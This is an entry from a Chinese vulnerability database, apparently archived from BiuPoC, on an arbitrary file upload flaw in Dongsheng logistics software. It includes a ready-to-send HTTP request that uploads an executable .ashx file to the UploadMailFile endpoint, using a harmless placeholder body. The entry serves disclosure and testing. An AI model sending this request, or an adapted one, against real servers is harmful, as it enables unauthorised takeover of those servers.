---
title: 东胜物流系统UploadMailFile存在文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: 东胜
product: 东胜物流管理软件
published: '2022-09-13'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2022-3888.html
biupoc_url: https://poc.biu.life/ti/wgTj6m-jn2x_H5UDn6z1biTIL2Iaolu3p0kxYcYbiqJ-ZXTt9208YVTg6OTdf1-NrA6z51T7wf5mo0mMOT2CILyWQZV9_kzxNehZR0-v7tvzvWs
references:
- https://www.ddpoc.com/DVB-2022-3888.html
---

# 东胜物流系统UploadMailFile存在文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wgTj6m-jn2x_H5UDn6z1biTIL2Iaolu3p0kxYcYbiqJ-ZXTt9208YVTg6OTdf1-NrA6z51T7wf5mo0mMOT2CILyWQZV9_kzxNehZR0-v7tvzvWs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：东胜物流管理软件
- **收录日期**：2022-09-13
- **PoC 状态**：Public

## 描述

青岛东胜伟业软件有限公司初创于 2004 年 11月(前身为青岛景宏物流信息技术有限公司)，公司主要业务范围为航运物流相关环节的产品和服务。青岛东胜伟业软件有限公司东胜物流软件存在文件上传漏洞，攻击者可利用该漏洞获取服务器权限。

## PoC

```http
POST /CommMng/Print/UploadMailFile HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Length: 234


------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="LoadFile"; filename="1.ashx"
Content-Type: application/octet-stream

12312

------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

独立文件：[`pocs/2022/2022_东胜物流系统uploadmailfile存在文件上传漏洞.http`](../../pocs/2022/2022_东胜物流系统uploadmailfile存在文件上传漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2022-3888.html
